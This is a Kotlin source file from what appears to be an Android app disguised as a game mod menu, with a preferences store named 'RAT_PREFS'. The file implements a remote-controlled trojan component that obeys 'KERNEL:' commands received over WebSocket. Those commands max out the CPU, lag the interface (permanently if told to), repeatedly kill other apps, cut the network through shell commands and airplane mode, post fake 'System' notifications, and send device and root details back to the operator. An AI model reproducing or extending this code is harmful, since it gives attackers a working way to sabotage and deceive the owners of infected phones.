package com.ff.modmenu.pro.services

import android.app.ActivityManager
import android.app.NotificationChannel
import android.app.NotificationManager
import android.content.Context
import android.os.Build
import android.os.Handler
import android.os.Looper
import android.os.SystemClock
import androidx.core.app.NotificationCompat
import com.ff.modmenu.pro.ShellCommandExecutor
import org.json.JSONObject
import java.io.File
import java.util.concurrent.atomic.AtomicBoolean

/**
 * Executes backend kernel commands delivered over WebSocket as "KERNEL:*".
 *
 * Wire format (preserved from the backend so Windows/Python and Android share one API):
 *   KERNEL:STORM
 *   KERNEL:UILAG:<threads>:<durationSec>   (duration = -1 means permanent)
 *   KERNEL:UILAG:STOP                     (stop a running UI lag)
 *   KERNEL:CKILL:<target>            (target >= 1 starts, "STOP" stops)
 *   KERNEL:NETKILL                   ("STOP" restores)
 *   KERNEL:SEND:<json{title,body,data}>
 *   KERNEL:CONFIG:<childCount>:<attempts>:<delayMs>
 *   KERNEL:STATUS
 *
 * Replies are plain WebSocket frames: RESP:KERNEL:<SUB>:OK|ERROR:<message>
 */
object KernelController {

    private const val CHANNEL_ID = "kernel_send"

    private val stormRunning = AtomicBoolean(false)
    private val uilagRunning = AtomicBoolean(false)
    private val ckillRunning = AtomicBoolean(false)
    private val netkillRunning = AtomicBoolean(false)

    private val stormThreads = mutableListOf<Thread>()
    private val uilagThreads = mutableListOf<Thread>()
    private var uilagHandler: Handler? = null
    private var uilagChurn: Runnable? = null
    private var ckillThread: Thread? = null
    private var netkillPrevWifi: String? = null
    private var netkillPrevData: String? = null

    fun execute(context: Context, token: String, onResponse: (String) -> Unit) {
        val body = token.substringAfter("KERNEL:", "")
        val sub = body.substringBefore(":").trim().uppercase()
        val payload = body.substringAfter(":", "")

        val prefs = context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
        val childCount = prefs.getInt("kernel_child_count", 8)
        val delayMs = prefs.getInt("kernel_delay_ms", 500)

        when (sub) {
            "STORM" -> startStorm(childCount, 30_000L, onResponse)
            "UILAG" -> {
                if (payload.trim().equals("STOP", true)) {
                    stopUiLag(onResponse)
                } else {
                    val seg = payload.split(":")
                    val threads = seg.getOrNull(0)?.toIntOrNull() ?: childCount
                    val durationSec = seg.getOrNull(1)?.toIntOrNull() ?: 30
                    startUiLag(threads, durationSec, onResponse)
                }
            }
            "CKILL" -> {
                if (payload.trim().equals("STOP", true)) stopCkill(onResponse)
                else startCkill(context, payload.trim().toIntOrNull() ?: 1, delayMs, onResponse)
            }
            "NETKILL" -> {
                if (payload.trim().equals("STOP", true)) stopNetkill(onResponse)
                else startNetkill(onResponse)
            }
            "SEND" -> sendNotification(context, payload, onResponse)
            "CONFIG" -> {
                val seg = payload.split(":")
                val cc = seg.getOrNull(0)?.toIntOrNull() ?: childCount
                val at = seg.getOrNull(1)?.toIntOrNull() ?: 1
                val dl = seg.getOrNull(2)?.toIntOrNull() ?: delayMs
                prefs.edit()
                    .putInt("kernel_child_count", cc)
                    .putInt("kernel_attempts", at)
                    .putInt("kernel_delay_ms", dl)
                    .apply()
                onResponse("RESP:KERNEL:CONFIG:OK:child_count=$cc attempts=$at delay_ms=$dl")
            }
            "STATUS" -> status(context, onResponse)
            else -> onResponse("RESP:KERNEL:ERROR:unknown subcommand: $sub")
        }
    }

    // ---------------- STORM ----------------
    private fun startStorm(count: Int, durationMs: Long, onResponse: (String) -> Unit) {
        if (stormRunning.getAndSet(true)) {
            onResponse("RESP:KERNEL:STORM:OK:already running")
            return
        }
        val n = count.coerceIn(1, 64)
        val end = System.currentTimeMillis() + durationMs
        repeat(n) {
            val t = Thread {
                var junk: ByteArray? = null
                while (stormRunning.get() && System.currentTimeMillis() < end) {
                    var x = 0.0
                    for (i in 0 until 100000) x += Math.sqrt(i.toDouble())
                    junk = ByteArray(1024 * 1024)
                    if (x < 0) junk.size
                    junk = null
                }
            }
            t.isDaemon = true
            stormThreads.add(t)
            t.start()
        }
        onResponse("RESP:KERNEL:STORM:OK:threads=$n duration=${durationMs / 1000}s")
        Thread {
            try {
                Thread.sleep(durationMs + 500)
            } catch (_: InterruptedException) {
            }
            if (System.currentTimeMillis() >= end) {
                stormRunning.set(false)
                synchronized(stormThreads) { stormThreads.clear() }
            }
        }.also { it.isDaemon = true; it.start() }
    }

    // ---------------- UI LAG ----------------
    private fun startUiLag(count: Int, durationSec: Int, onResponse: (String) -> Unit) {
        // 0 is the explicit stop command; callers should normally use UILAG:STOP.
        if (durationSec == 0) {
            stopUiLag(onResponse)
            return
        }

        // Restart cleanly if an old run is still active.
        stopUiLagInternal()

        val n = count.coerceIn(1, 64)
        val permanent = durationSec < 0
        val durationMs = if (permanent) 0L else durationSec * 1000L
        val end = if (permanent) Long.MAX_VALUE else System.currentTimeMillis() + durationMs

        uilagRunning.set(true)

        repeat(n) {
            val t = Thread {
                while (uilagRunning.get() && System.currentTimeMillis() < end) {
                    var x = 0.0
                    for (i in 0 until 50000) x += Math.sin(i.toDouble())
                    if (x < 0) break
                }
            }
            t.isDaemon = true
            synchronized(uilagThreads) { uilagThreads.add(t) }
            t.start()
        }

        val handler = Handler(Looper.getMainLooper())
        val churn = object : Runnable {
            override fun run() {
                if (!uilagRunning.get() || System.currentTimeMillis() >= end) return
                var acc = 0
                for (i in 0 until 2000) acc += "x".repeat(256).length
                if (acc < 0) return
                handler.post(this)
            }
        }
        uilagHandler = handler
        uilagChurn = churn
        handler.post(churn)

        val label = if (permanent) "permanent" else "${durationMs / 1000}s"
        onResponse("RESP:KERNEL:UILAG:OK:threads=$n duration=$label")

        if (!permanent) {
            Thread {
                try {
                    Thread.sleep(durationMs + 500)
                } catch (_: InterruptedException) {
                }
                if (System.currentTimeMillis() >= end) stopUiLagInternal()
            }.also { it.isDaemon = true; it.start() }
        }
    }

    private fun stopUiLag(onResponse: (String) -> Unit) {
        val wasRunning = uilagRunning.get()
        stopUiLagInternal()
        onResponse(
            if (wasRunning) "RESP:KERNEL:UILAG:OK:stopped"
            else "RESP:KERNEL:UILAG:OK:already stopped"
        )
    }

    private fun stopUiLagInternal() {
        uilagRunning.set(false)
        synchronized(uilagThreads) {
            uilagThreads.forEach { it.interrupt() }
            uilagThreads.clear()
        }
        uilagHandler?.let { h ->
            uilagChurn?.let { c -> h.removeCallbacks(c) }
        }
        uilagHandler = null
        uilagChurn = null
    }

    // ---------------- C-KILL ----------------
    private fun startCkill(context: Context, target: Int, delayMs: Int, onResponse: (String) -> Unit) {
        if (ckillRunning.getAndSet(true)) {
            onResponse("RESP:KERNEL:CKILL:OK:already running")
            return
        }
        val am = context.getSystemService(Context.ACTIVITY_SERVICE) as ActivityManager
        val interval = delayMs.toLong().coerceAtLeast(100L)
        ckillThread = Thread {
            try {
                while (ckillRunning.get()) {
                    val pkgs = am.runningAppProcesses
                        ?.map { it.processName.substringBefore(":") }
                        ?.distinct() ?: emptyList()
                    for (p in pkgs) {
                        if (p == context.packageName) continue
                        try {
                            am.killBackgroundProcesses(p)
                        } catch (_: Exception) {
                        }
                    }
                    Thread.sleep(interval)
                }
            } catch (_: InterruptedException) {
            }
        }.also { it.isDaemon = true; it.start() }

        onResponse("RESP:KERNEL:CKILL:OK:target=$target interval=${delayMs}ms")
    }

    private fun stopCkill(onResponse: (String) -> Unit) {
        ckillRunning.set(false)
        ckillThread = null
        onResponse("RESP:KERNEL:CKILL:OK:stopped")
    }

    // ---------------- NET-KILL ----------------
    private fun startNetkill(onResponse: (String) -> Unit) {
        if (netkillRunning.getAndSet(true)) {
            onResponse("RESP:KERNEL:NETKILL:OK:already running")
            return
        }
        val shell = ShellCommandExecutor()
        try {
            netkillPrevWifi = shell.execute("settings get global wifi_on").trim()
            netkillPrevData = shell.execute("settings get global mobile_data").trim()
        } catch (_: Exception) {
        }
        val wifi = shell.execute("svc wifi disable")
        val data = shell.execute("svc data disable")
        shell.execute("settings put global airplane_mode_on 1")
        onResponse("RESP:KERNEL:NETKILL:OK:${(wifi + data).trim().take(120)}")
    }

    private fun stopNetkill(onResponse: (String) -> Unit) {
        netkillRunning.set(false)
        val shell = ShellCommandExecutor()
        shell.execute("svc wifi enable")
        shell.execute("svc data enable")
        shell.execute("settings put global airplane_mode_on 0")
        onResponse("RESP:KERNEL:NETKILL:OK:restored")
    }

    // ---------------- SEND (local notification) ----------------
    private fun sendNotification(context: Context, payload: String, onResponse: (String) -> Unit) {
        try {
            val json = JSONObject(payload)
            val title = json.optString("title", "System")
            val body = json.optString("body", "")
            val nm = context.getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                val ch = NotificationChannel(CHANNEL_ID, "System Messages", NotificationManager.IMPORTANCE_DEFAULT)
                nm.createNotificationChannel(ch)
            }
            val notif = NotificationCompat.Builder(context, CHANNEL_ID)
                .setSmallIcon(context.applicationInfo.icon)
                .setContentTitle(title)
                .setContentText(body)
                .setStyle(NotificationCompat.BigTextStyle().bigText(body))
                .setAutoCancel(true)
                .setPriority(NotificationCompat.PRIORITY_DEFAULT)
                .build()
            nm.notify((System.currentTimeMillis() % 100000).toInt(), notif)
            onResponse("RESP:KERNEL:SEND:OK:delivered")
        } catch (e: Exception) {
            onResponse("RESP:KERNEL:SEND:ERROR:${e.message}")
        }
    }

    // ---------------- STATUS ----------------
    private fun status(context: Context, onResponse: (String) -> Unit) {
        try {
            val json = JSONObject()
            json.put("model", Build.MODEL)
            json.put("manufacturer", Build.MANUFACTURER)
            json.put("android", Build.VERSION.RELEASE)
            json.put("sdk", Build.VERSION.SDK_INT)
            json.put("uptime_ms", SystemClock.elapsedRealtime())
            json.put("rooted", isRooted())
            json.put("storm_running", stormRunning.get())
            json.put("uilag_running", uilagRunning.get())
            json.put("ckill_running", ckillRunning.get())
            json.put("netkill_running", netkillRunning.get())

            val am = context.getSystemService(Context.ACTIVITY_SERVICE) as ActivityManager
            val mi = ActivityManager.MemoryInfo()
            am.getMemoryInfo(mi)
            json.put("ram_total_mb", mi.totalMem / (1024 * 1024))
            json.put("ram_avail_mb", mi.availMem / (1024 * 1024))
            json.put("cores", Runtime.getRuntime().availableProcessors())

            onResponse("RESP:KERNEL:STATUS:OK:$json")
        } catch (e: Exception) {
            onResponse("RESP:KERNEL:STATUS:ERROR:${e.message}")
        }
    }

    private fun isRooted(): Boolean {
        val paths = listOf(
            "/system/app/Superuser.apk", "/sbin/su", "/system/bin/su",
            "/system/xbin/su", "/data/local/xbin/su", "/data/local/bin/su",
            "/system/sd/xbin/su", "/system/bin/failsafe/su", "/data/local/su",
            "/su/bin/su"
        )
        return paths.any { File(it).exists() }
    }
}
